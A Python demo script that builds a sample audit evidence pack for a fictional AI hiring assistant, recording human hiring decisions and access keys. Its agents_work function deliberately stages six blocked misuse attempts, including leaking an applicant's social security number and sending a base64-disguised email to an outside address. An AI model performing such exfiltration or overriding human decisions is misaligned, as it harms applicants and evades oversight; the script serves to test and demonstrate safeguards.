"""Make a sample evidence pack for a company that sells an AI hiring tool.

    python run.py                 # everything recorded
    python run.py --leave-one-out # one rejection never reaches the evidence
    python run.py --timestamp     # also ask an outside service for a timestamp

Everyone in it is made up. The agent is a script, so no AI model is called.
Nothing leaves this computer except, with --timestamp, one hash.
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import sys

import air_blackbox as air

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path[:0] = [HERE, os.path.join(HERE, "..", "hiring-agent-report")]
from desk import Desk  # noqa: E402
from keyring import Key, KeyGate, Keyring  # noqa: E402
from pack import write_pack  # noqa: E402

PRODUCT, SECURITY = "Dana Whitlock, Head of Product", "Luis Ferrer, Security Lead"
MANAGER = "Morgan Reyes, Hiring Manager"
CRITERIA = ["At least 2 years leading a shift, or equal experience", "Can work weekends"]

KEYS = [
    Key("read-applications", "hiring-assistant", ("read_application",), PRODUCT, SECURITY, "2026-11-03"),
    Key("message-hiring-team", "hiring-assistant", ("send_message",), PRODUCT, SECURITY, "2026-11-03"),
    Key("manage-applications", "hiring-assistant", ("delete_application",), "", SECURITY, "2026-11-03"),  # no owner
    Key("sourcing-trial", "sourcing-bot", ("read_application",), PRODUCT, SECURITY, "2026-09-14"),
]

# applicant, what the AI suggested, what the person decided, the person's reason
DECISIONS = [
    ("A-101", "advance", "advance", "Runs a full shift today"),
    ("A-102", "reject", "reject", "The role needs lead experience"),
    ("A-103", "advance", "advance", "Four years as a lead"),
    ("A-104", "reject", "advance", "Trained and supervised crews for five years"),  # overruled the AI
    ("A-105", "reject", "reject", "The role includes weekend shifts"),
    ("A-106", "advance", "advance", "Three years as a lead"),
    ("A-107", "reject", "reject", ""),  # no reason given: the pack should say so
    ("A-108", "advance", "advance", "Has run two sites"),
]


def agents_work(gate: KeyGate, desk: Desk, rec, secret: dict) -> None:
    def ask(tool, purpose, key, agent="hiring-assistant", **args):
        return gate.call(tool, purpose, agent=agent, secret=secret[key], **args)

    for ref, suggested, _, _ in DECISIONS:
        ask("read_application", f"Read application {ref}", "read-applications", ref=ref)
        rec.action("suggest_outcome", f"Suggested an outcome for {ref} to the hiring manager", ref=ref, suggested=suggested)
    ask("send_message", "Told the hiring team the shortlist is ready", "message-hiring-team", to="hiring-team",
        body="The shortlist for the shift lead role is ready for your review.")

    # Six things that should not happen.
    ssn, email = desk.db.execute("SELECT ssn, email FROM applications WHERE ref = 'A-103'").fetchone()
    ask("send_message", "Tried to send an applicant's social security number to the hiring team",
        "message-hiring-team", to="hiring-team", body=f"A-103 background check: {ssn}")
    ask("send_message", "Tried to send applicant details to an outside address, in disguise",
        "message-hiring-team", to="talent-data@outside.example", body=base64.b64encode(email.encode()).decode())
    ask("delete_application", "Tried to delete an application", "manage-applications", ref="A-104")
    ask("decide", "Tried to reject an applicant itself", "read-applications", ref="A-105", outcome="reject")
    ask("read_application", "Tried to use another agent's key", "sourcing-trial", ref="A-101")
    ask("read_application", "Tried to read an application after its access ended", "sourcing-trial",
        agent="sourcing-bot", ref="A-101")


def people_decide(desk: Desk, rec, skip: str = "") -> None:
    for ref, _, outcome, reason in DECISIONS:
        desk.decide(ref, outcome, MANAGER, reason)
        if ref != skip:
            rec.action("advance_candidate" if outcome == "advance" else "reject_candidate", f"{ref}: {outcome}",
                       human_reviewer=MANAGER, decision_type=outcome, review_reason=reason, ref=ref, reason=reason)


def main(argv=None) -> dict:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", default="hiring-evidence-pack", help="a new folder for the results")
    ap.add_argument("--leave-one-out", action="store_true", help="forget to record one rejection")
    ap.add_argument("--timestamp", action="store_true", help="ask an outside service to timestamp the evidence")
    a = ap.parse_args(argv)
    if os.path.exists(a.out):
        sys.exit(f"{a.out} already exists. Choose a new folder with --out.")
    os.makedirs(a.out)

    desk = Desk(os.path.join(a.out, "hiring-system.db"))
    rec = air.record("hiring-assistant", runs_dir=os.path.join(a.out, "records"),
                     covenant=os.path.join(HERE, "covenant.yaml"), anchor=a.timestamp)
    with rec:
        rec.action("run_started", "Shift lead role, eight applications")
        rec.action("criteria_set", "What the role asks for", criteria=CRITERIA, set_by=MANAGER)
        keyring = Keyring(rec)
        secret = {k.name: keyring.approve(k) for k in KEYS}
        keyring.shut_off("sourcing-trial", SECURITY, "2026-12-01")
        gate = KeyGate(desk, rec, os.path.join(a.out, "tombstone-log.jsonl"), keyring)
        agents_work(gate, desk, rec, secret)
        people_decide(desk, rec, skip="A-105" if a.leave_one_out else "")
        rec.action("run_finished", "All eight applications decided")

    account = os.path.join(a.out, "hiring-system-account.json")
    with open(account, "w") as f:
        json.dump(desk.account(), f, indent=1)
    out = os.path.join(a.out, "evidence-pack.html")
    summary = write_pack(rec.bundle_path, account, gate.ledger.path, out)
    print("\n".join(summary["attention"] or ["Nothing needs a follow-up."]))
    print(f"\nPack:     {out}\nEvidence: {rec.bundle_path}")
    return {**summary, "bundle": rec.bundle_path, "pack": out, "secrets": list(secret.values())}


if __name__ == "__main__":
    main()
